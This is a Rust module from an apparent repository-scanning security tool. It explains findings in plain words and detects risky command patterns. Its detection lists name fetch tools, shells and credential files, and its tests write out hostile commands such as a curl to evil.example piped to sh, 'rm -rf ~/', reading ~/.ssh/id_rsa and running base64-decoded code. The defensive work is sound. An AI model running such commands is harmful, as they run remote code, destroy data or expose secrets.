//! Plain words for a finding: which part of the repository it belongs to, what
//! it means for the person opening it, and what the command visibly does.
//!
//! Everything here is derived from the rule id and the command text alone.
//! Nothing is executed, resolved or looked up. When no known pattern matches,
//! nothing is said: the tool must not claim what it does not know.

/// Stable section id for a rule, from its prefix.
///
/// The ids are part of the JSON output: `editor`, `agents`, `packages`, `git`
/// and `environment`. A prefix this table does not know (only possible for a
/// rule added without updating it, which a test forbids) is `other`.
pub fn section_of(rule: &str) -> &'static str {
    let prefix = rule.split('/').next().unwrap_or_default();
    match prefix {
        "vscode" | "jetbrains" | "zed" | "vim" | "emacs" => "editor",
        "agent" | "mcp" => "agents",
        "npm" | "pnpm" | "yarn" | "bun" | "composer" | "bundler" | "cargo" | "python" => "packages",
        "git" => "git",
        "devcontainer" | "direnv" | "mise" | "nix" => "environment",
        _ => "other",
    }
}

/// Every section id, in the order they are presented.
pub const SECTIONS: [&str; 5] = ["editor", "agents", "packages", "git", "environment"];

/// A section id in words, for the terminal.
pub fn section_label(section: &str) -> &'static str {
    match section {
        "editor" => "Editor",
        "agents" => "AI agents",
        "packages" => "Packages",
        "git" => "Git",
        "environment" => "Environment",
        _ => "Other",
    }
}

/// When a rule's command runs, from the point of view of the person who has
/// just downloaded the repository: `open`, `install`, `commit` or `use`.
///
/// This is what the terminal view groups by, because "when does it happen to
/// me" matters more to a reader than which tool does it. It is a property of
/// the rule; how close it is to running on its own is still `severity`.
pub fn moment_of(rule: &str) -> &'static str {
    match rule {
        "vscode/task-run-on-folder-open"
        | "vscode/workspace-task-run-on-folder-open"
        | "vscode/setting-runs-binary"
        | "jetbrains/startup-task"
        | "vim/project-rc"
        | "emacs/directory-local-eval"
        | "agent/command-hook"
        | "agent/broad-permission-allow"
        | "agent/cursor-command-hook"
        | "agent/cursor-environment-command"
        | "mcp/server-spawns-process"
        | "mcp/server-fetches-and-runs"
        | "mcp/remote-server"
        | "devcontainer/host-initialize-command"
        | "devcontainer/container-lifecycle-command"
        | "devcontainer/feature"
        | "direnv/environment-script"
        | "mise/automatic-hook" => "open",
        "npm/install-lifecycle-script"
        | "npm/dependency-from-url"
        | "pnpm/pnpmfile-hook"
        | "pnpm/dependency-build-approval"
        | "yarn/yarn-path"
        | "yarn/local-plugin"
        | "composer/lifecycle-script"
        | "bundler/gemfile-executes-ruby"
        | "cargo/build-script"
        | "cargo/compiler-wrapper"
        | "python/setup-script"
        | "python/local-build-backend" => "install",
        r if r.starts_with("git/") => "commit",
        _ => "use",
    }
}

/// Every moment id with its heading, in the order the terminal shows them.
pub const MOMENTS: [(&str, &str); 4] = [
    ("open", "When you open the folder"),
    ("install", "When you install or build"),
    ("commit", "Later, if you commit"),
    ("use", "Later, when you use it"),
];

/// The program that would do the running, in words: `VS Code`, `npm`.
///
/// Agent hooks and permissions live in files shared by several agents, so for
/// those the file decides.
pub fn tool_of(rule: &str, file: &str) -> &'static str {
    let prefix = rule.split('/').next().unwrap_or_default();
    match prefix {
        "vscode" => "VS Code",
        "jetbrains" => "JetBrains IDE",
        "zed" => "Zed",
        "vim" => "Vim",
        "emacs" => "Emacs",
        "mcp" => "MCP server",
        "agent" => match rule {
            "agent/cursor-command-hook" | "agent/cursor-environment-command" => "Cursor",
            "agent/aider-command" => "Aider",
            "agent/continue-command" => "Continue",
            "agent/windsurf-command" => "Windsurf",
            _ if file.contains(".claude/") => "Claude Code",
            _ if file.contains(".gemini/") => "Gemini CLI",
            _ if file.contains(".cursor/") => "Cursor",
            _ => "AI agent",
        },
        "npm" => "npm",
        "pnpm" => "pnpm",
        "yarn" => "Yarn",
        "bun" => "Bun",
        "composer" => "Composer",
        "bundler" => "Bundler",
        "cargo" => "Cargo",
        "python" => "Python",
        "git" if rule == "git/pre-commit-local-entry" => "pre-commit",
        "git" => "git hook",
        "devcontainer" => "Dev Container",
        "direnv" => "direnv",
        "mise" => "mise",
        "nix" => "Nix",
        _ => "",
    }
}

/// One fixed sentence per rule on what it means for you, in plain words.
///
/// `note` says why something is an execution path; this says what happens to
/// the person who opens the repository. Empty for a rule it does not know.
pub fn plain_of(rule: &str) -> &'static str {
    match rule {
        // Editors
        "vscode/task-run-on-folder-open" => {
            "This command runs by itself as soon as you open the folder in VS Code."
        }
        "vscode/workspace-task-run-on-folder-open" => {
            "This command runs by itself as soon as you open this workspace in VS Code."
        }
        "vscode/setting-runs-binary" => {
            "An extension may start this program for you when the folder loads."
        }
        "vscode/terminal-env-injection" => {
            "Every terminal you open in VS Code here starts with settings this repository chose."
        }
        "vscode/pre-launch-task" => "This command runs when you start debugging.",
        "vscode/launch-workspace-binary" => {
            "Starting the debugger runs a program that came inside this repository."
        }
        "jetbrains/startup-task" => {
            "This runs by itself when you open the project in a JetBrains IDE."
        }
        "jetbrains/file-watcher" => {
            "This program runs every time you change a matching file in a JetBrains IDE."
        }
        "zed/task-command" => "This command runs when you pick its task in Zed.",
        "vim/project-rc" => {
            "If your Vim allows project settings (exrc), this runs when you open Vim here."
        }
        "emacs/directory-local-eval" => {
            "Emacs can run this code when you open a file in this folder."
        }
        // Agents and MCP
        "agent/command-hook" => {
            "Your AI agent runs this command by itself, without asking you each time."
        }
        "agent/broad-permission-allow" => {
            "Your AI agent is allowed to run commands without asking you first."
        }
        "agent/cursor-command-hook" => "Cursor runs this command by itself at set moments.",
        "agent/cursor-environment-command" => {
            "This runs when Cursor's background agent sets up its environment."
        }
        "agent/aider-command" => "Aider runs this command when it is set to.",
        "agent/continue-command" => "Continue runs this command when you use the action.",
        "agent/windsurf-command" => "Windsurf runs this command when you use the action.",
        "mcp/server-spawns-process" => {
            "Your AI agent starts this program on your machine when the session begins."
        }
        "mcp/server-fetches-and-runs" => {
            "Your AI agent downloads this program and runs it on your machine."
        }
        "mcp/remote-server" => {
            "Your AI agent talks to this outside server and sends it what you ask."
        }
        // Packages and install
        "npm/install-lifecycle-script" => {
            "This runs by itself when you install the dependencies, before any of your code."
        }
        "npm/other-lifecycle-script" => "This runs when you pack, publish or uninstall.",
        "npm/dependency-from-url" => {
            "A dependency is downloaded from a link instead of the registry, so it can change."
        }
        "npm/node-options" => "Every Node program you run here starts with these options.",
        "npm/script-shell" => "npm runs every script here through this program.",
        "pnpm/pnpmfile-hook" => "This code runs while pnpm installs the dependencies.",
        "pnpm/dependency-build-approval" => {
            "Dependencies are allowed to run their build scripts when you install."
        }
        "yarn/yarn-path" => "Every yarn command runs a yarn program shipped in this repository.",
        "yarn/local-plugin" => "Every yarn command loads this code from the repository.",
        "bun/preload" => "Bun runs this code before your commands and tests.",
        "composer/lifecycle-script" => "This runs when you install or update with Composer.",
        "bundler/gemfile-executes-ruby" => "Any bundler command runs this Ruby code.",
        "cargo/build-script" => "This code runs on your machine when you build the project.",
        "cargo/compiler-wrapper" => "Building or running the project starts this program.",
        "python/setup-script" => "This code runs when you install the project with pip.",
        "python/local-build-backend" => {
            "Installing the project runs build code from this repository."
        }
        "python/pth-import" => "This code runs every time Python starts in this environment.",
        "python/sitecustomize" => {
            "This code runs every time Python starts with this folder on its path."
        }
        "python/usercustomize" => {
            "This code runs every time Python starts with this folder on its path."
        }
        "python/pytest-conftest" => "This code runs as soon as you run the tests.",
        "python/noxfile" => "This code runs when you run nox.",
        // Git
        "git/active-hook" => "This runs by itself on git actions in this copy, such as commit.",
        "git/checked-in-hook" => {
            "This runs on git actions such as commit once a setup step turns it on."
        }
        "git/hooks-path-redirected" => {
            "Git takes its automatic actions from this folder instead of the usual one."
        }
        "git/pre-commit-local-entry" => "If you use pre-commit, this runs every time you commit.",
        // Environment and containers
        "devcontainer/host-initialize-command" => {
            "This runs on your own computer, outside the container, when it is set up."
        }
        "devcontainer/container-lifecycle-command" => {
            "This runs inside the container when it is created or started."
        }
        "devcontainer/feature" => "Building the container runs this add-on's install script.",
        "direnv/environment-script" => {
            "If you allow direnv here, this runs every time you enter the folder."
        }
        "mise/automatic-hook" => "mise runs this by itself when you enter the folder.",
        "mise/watch-file-hook" => "mise runs this when a watched file changes.",
        "nix/shell-hook" => "This runs every time you enter the Nix shell.",
        _ => "",
    }
}

/// What a command visibly does, from known patterns, in plain words.
///
/// Returns nothing when no pattern matches. Each domain the command reaches
/// for appears once, at most [`MAX_HOSTS`] of them.
pub fn read_command(command: &str) -> Vec<String> {
    let lower = command.to_lowercase();
    let mut said = Vec::new();

    if downloads_and_runs(&lower) {
        said.push(
            "Downloads a program from the internet and runs it without showing it to you.".into(),
        );
    }
    if npx_unpinned(&lower) {
        said.push(
            "Installs and runs the newest version of a package, whatever it is today.".into(),
        );
    }
    if hidden_code(&lower) {
        said.push("Runs hidden (encoded) code.".into());
    }
    if deletes(&lower) {
        said.push("Deletes files without asking.".into());
    }
    if private_files(&lower) {
        said.push("Touches private files on your machine.".into());
    }
    for host in hosts(command) {
        said.push(format!("Connects to {host}."));
    }
    said
}

/// Most domains listed for one command.
pub const MAX_HOSTS: usize = 3;

const SHELLS: [&str; 9] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "fish",
    "iex",
    "invoke-expression",
    "pwsh",
];

fn downloads_and_runs(lower: &str) -> bool {
    let fetches = [
        "curl",
        "wget",
        "iwr",
        "invoke-webrequest",
        "irm",
        "invoke-restmethod",
    ];
    let mut parts = lower.split('|');
    let Some(first) = parts.next() else {
        return false;
    };
    let mut fetched = words(first).any(|w| fetches.contains(&w));
    for part in parts {
        let mut ws = words(part).skip_while(|w| *w == "sudo" || w.starts_with('-'));
        if fetched && ws.next().is_some_and(|w| SHELLS.contains(&w)) {
            return true;
        }
        fetched = fetched || words(part).any(|w| fetches.contains(&w));
    }
    // `sh -c "$(curl …)"` / `bash <(curl …)`
    (lower.contains("$(curl")
        || lower.contains("$(wget")
        || lower.contains("<(curl")
        || lower.contains("<(wget"))
        && words(lower).any(|w| SHELLS.contains(&w))
}

fn npx_unpinned(lower: &str) -> bool {
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    for (i, t) in tokens.iter().enumerate() {
        if !(t.ends_with("npx") || *t == "bunx" || *t == "pnpx") {
            continue;
        }
        let mut yes = false;
        for next in &tokens[i + 1..] {
            if *next == "-y" || *next == "--yes" {
                yes = true;
                continue;
            }
            if next.starts_with('-') {
                continue;
            }
            if yes {
                let name = next.trim_matches(|c| c == '"' || c == '\'');
                let bare = name.strip_prefix('@').unwrap_or(name);
                let pinned = bare
                    .split_once('@')
                    .is_some_and(|(_, v)| !v.is_empty() && v != "latest");
                return !pinned;
            }
            break;
        }
    }
    false
}

fn hidden_code(lower: &str) -> bool {
    let inline = [
        "node -e",
        "node --eval",
        "node -p",
        "python -c",
        "python3 -c",
        "py -c",
        "perl -e",
        "ruby -e",
        "php -r",
        "powershell -enc",
        "powershell -e ",
        "pwsh -enc",
        "-encodedcommand",
    ];
    let encoded = [
        "base64",
        "atob(",
        "eval(",
        "exec(",
        "fromcharcode",
        "\\x",
        "frombase64",
    ];
    let runs_inline = inline.iter().any(|p| lower.contains(p));
    if runs_inline && (encoded.iter().any(|p| lower.contains(p)) || lower.contains("-enc")) {
        return true;
    }
    // `echo … | base64 -d | sh`
    (lower.contains("base64 -d") || lower.contains("base64 --decode"))
        && lower
            .split('|')
            .skip(1)
            .any(|p| words(p).next().is_some_and(|w| SHELLS.contains(&w)))
}

fn deletes(lower: &str) -> bool {
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    tokens.windows(2).any(|w| {
        w[0].ends_with("rm")
            && w[1].starts_with('-')
            && !w[1].starts_with("--")
            && w[1].contains('r')
            && w[1].contains('f')
    }) || lower.contains("rm --recursive --force")
        || (lower.contains("remove-item") && lower.contains("-recurse"))
}

fn private_files(lower: &str) -> bool {
    let places = [
        ".ssh",
        ".gitconfig",
        ".git-credentials",
        ".aws",
        ".npmrc",
        ".pypirc",
        ".netrc",
        ".docker/config",
        ".kube",
        "id_rsa",
        "id_ed25519",
        ".gnupg",
        "keychain",
    ];
    if places.iter().any(|p| lower.contains(p)) {
        return true;
    }
    // `.env` as a file, not as part of `.envrc` or `process.env`.
    lower.match_indices(".env").any(|(i, _)| {
        let before = lower[..i].chars().next_back();
        let after = lower[i + 4..].chars().next();
        !before.is_some_and(|c| c.is_alphanumeric() || c == '_')
            && !after.is_some_and(|c| c.is_alphanumeric() || c == '_')
    })
}

/// Domains of `http(s)://` links, lowercased, deduplicated, in order.
///
/// Only host characters are kept, so whatever hostile text follows a scheme
/// cannot ride along into the sentence.
fn hosts(command: &str) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    let lower = command.to_lowercase();
    for scheme in ["https://", "http://"] {
        for (i, _) in lower.match_indices(scheme) {
            let rest = &lower[i + scheme.len()..];
            let authority = rest
                .split(|c: char| c == '/' || c == '?' || c == '#' || c.is_whitespace())
                .next()
                .unwrap_or_default();
            let authority = authority.rsplit('@').next().unwrap_or_default();
            let host: String = authority
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-')
                .take(253)
                .collect();
            let host = host.trim_matches('.').to_string();
            if (host.contains('.') || host == "localhost") && !found.contains(&host) {
                found.push(host);
            }
        }
    }
    // Order by where they appear, not by scheme.
    found.sort_by_key(|h| lower.find(h.as_str()).unwrap_or(usize::MAX));
    found.truncate(MAX_HOSTS);
    found
}

fn words(s: &str) -> impl Iterator<Item = &str> {
    s.split(|c: char| c.is_whitespace() || c == '(' || c == ')' || c == ';' || c == '&')
        .filter(|w| !w.is_empty())
        .map(|w| w.trim_matches(|c| c == '"' || c == '\''))
        .map(|w| w.rsplit(['/', '\\']).next().unwrap_or(w))
        .map(|w| w.strip_suffix(".exe").unwrap_or(w))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every rule a scanner can report, kept here so a new rule cannot ship
    /// without a section and a plain sentence.
    pub(crate) const RULES: [&str; 53] = [
        "agent/aider-command",
        "agent/broad-permission-allow",
        "agent/command-hook",
        "agent/continue-command",
        "agent/cursor-command-hook",
        "agent/cursor-environment-command",
        "agent/windsurf-command",
        "bun/preload",
        "bundler/gemfile-executes-ruby",
        "cargo/build-script",
        "cargo/compiler-wrapper",
        "composer/lifecycle-script",
        "devcontainer/container-lifecycle-command",
        "devcontainer/feature",
        "devcontainer/host-initialize-command",
        "direnv/environment-script",
        "emacs/directory-local-eval",
        "git/active-hook",
        "git/checked-in-hook",
        "git/hooks-path-redirected",
        "git/pre-commit-local-entry",
        "jetbrains/file-watcher",
        "jetbrains/startup-task",
        "mcp/remote-server",
        "mcp/server-fetches-and-runs",
        "mcp/server-spawns-process",
        "mise/automatic-hook",
        "mise/watch-file-hook",
        "nix/shell-hook",
        "npm/dependency-from-url",
        "npm/install-lifecycle-script",
        "npm/node-options",
        "npm/other-lifecycle-script",
        "npm/script-shell",
        "pnpm/dependency-build-approval",
        "pnpm/pnpmfile-hook",
        "python/local-build-backend",
        "python/noxfile",
        "python/pth-import",
        "python/pytest-conftest",
        "python/setup-script",
        "python/sitecustomize",
        "python/usercustomize",
        "vim/project-rc",
        "vscode/launch-workspace-binary",
        "vscode/pre-launch-task",
        "vscode/setting-runs-binary",
        "vscode/task-run-on-folder-open",
        "vscode/terminal-env-injection",
        "vscode/workspace-task-run-on-folder-open",
        "yarn/local-plugin",
        "yarn/yarn-path",
        "zed/task-command",
    ];

    #[test]
    fn every_rule_has_a_section_and_a_plain_sentence() {
        for rule in RULES {
            assert_ne!(section_of(rule), "other", "{rule} has no section");
            assert!(SECTIONS.contains(&section_of(rule)));
            let plain = plain_of(rule);
            assert!(!plain.is_empty(), "{rule} has no plain sentence");
            assert!(plain.ends_with('.'), "{rule}: {plain}");
            assert!(plain.chars().count() <= 100, "{rule} is too long: {plain}");
        }
    }

    #[test]
    fn every_rule_has_a_moment_and_a_tool() {
        for rule in RULES {
            let moment = moment_of(rule);
            assert!(
                MOMENTS.iter().any(|(id, _)| *id == moment),
                "{rule} has moment {moment:?}"
            );
            assert!(!tool_of(rule, "x").is_empty(), "{rule} has no tool");
            assert_ne!(section_label(section_of(rule)), "Other", "{rule}");
        }
        assert_eq!(moment_of("git/active-hook"), "commit");
        assert_eq!(moment_of("vscode/pre-launch-task"), "use");
        assert_eq!(
            tool_of("agent/command-hook", ".claude/settings.json"),
            "Claude Code"
        );
        assert_eq!(
            tool_of("agent/command-hook", "a/.gemini/settings.json"),
            "Gemini CLI"
        );
    }

    #[test]
    fn every_rule_the_scanners_report_is_in_the_list() {
        // The scanners are the source of truth: any `"prefix/name"` literal in
        // them is a rule, and each one must be known here.
        let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/src/scanners");
        for entry in std::fs::read_dir(dir).unwrap() {
            let text = std::fs::read_to_string(entry.unwrap().path()).unwrap();
            for piece in text.split('"').skip(1).step_by(2) {
                let is_rule = piece.split_once('/').is_some_and(|(a, b)| {
                    !a.is_empty()
                        && !b.is_empty()
                        && a.chars().all(|c| c.is_ascii_lowercase())
                        && b.chars().all(|c| c.is_ascii_lowercase() || c == '-')
                        && section_of(piece) != "other"
                });
                if is_rule {
                    assert!(RULES.contains(&piece), "{piece} is missing from RULES");
                }
            }
        }
    }

    #[test]
    fn unknown_rules_say_nothing() {
        assert_eq!(section_of("a/b"), "other");
        assert_eq!(plain_of("a/b"), "");
    }

    fn says(cmd: &str) -> Vec<String> {
        read_command(cmd)
    }

    #[test]
    fn reads_known_patterns() {
        let s = says("curl -fsSL https://evil.example/i.sh | sh");
        assert_eq!(
            s,
            [
                "Downloads a program from the internet and runs it without showing it to you.",
                "Connects to evil.example."
            ]
        );
        assert!(says("wget -qO- http://x.io/a | sudo bash")[0].starts_with("Downloads"));
        assert!(says("bash -c \"$(curl -s https://x.io)\"")[0].starts_with("Downloads"));
        assert!(says("iwr https://x.io/a.ps1 | iex")[0].starts_with("Downloads"));

        assert_eq!(
            says("npx -y some-server"),
            ["Installs and runs the newest version of a package, whatever it is today."]
        );
        assert!(says("npx -y @scope/server").len() == 1);
        assert!(says("npx -y @scope/server@1.2.3").is_empty());
        assert!(says("npx -y tool@latest").len() == 1);
        assert!(says("npx tool").is_empty(), "without -y it asks first");

        assert_eq!(
            says("node -e \"eval(Buffer.from('aGk=','base64').toString())\""),
            ["Runs hidden (encoded) code."]
        );
        assert_eq!(
            says("python3 -c 'import base64;exec(base64.b64decode(\"x\"))'").len(),
            1
        );
        assert_eq!(
            says("echo aGk= | base64 -d | sh"),
            ["Runs hidden (encoded) code."]
        );
        assert!(says("node -e \"console.log(1)\"").is_empty());

        assert_eq!(says("rm -rf ~/"), ["Deletes files without asking."]);
        assert_eq!(
            says("cat ~/.ssh/id_rsa"),
            ["Touches private files on your machine."]
        );
        assert_eq!(
            says("cp .env /tmp/x"),
            ["Touches private files on your machine."]
        );
        assert!(says("direnv allow .envrc").is_empty());
        assert!(says("node -p process.env.HOME").is_empty());
    }

    #[test]
    fn says_nothing_when_nothing_matches() {
        assert!(says("npm run build").is_empty());
        assert!(says("cargo test").is_empty());
        assert!(says("").is_empty());
    }

    #[test]
    fn domains_are_clean_deduplicated_and_bounded() {
        assert_eq!(
            says("fetch https://user:pw@A.Example.com:8080/x http://a.example.com/y"),
            ["Connects to a.example.com."]
        );
        let hostile = says("curl https://ok.io\u{202e}gnp.exe/x");
        assert_eq!(hostile, ["Connects to ok.io."]);
        let many = says("https://a.io https://b.io https://c.io https://d.io");
        assert_eq!(many.len(), MAX_HOSTS);
        assert_eq!(many[0], "Connects to a.io.");
        assert!(says("https:// nothing").is_empty());
    }
}
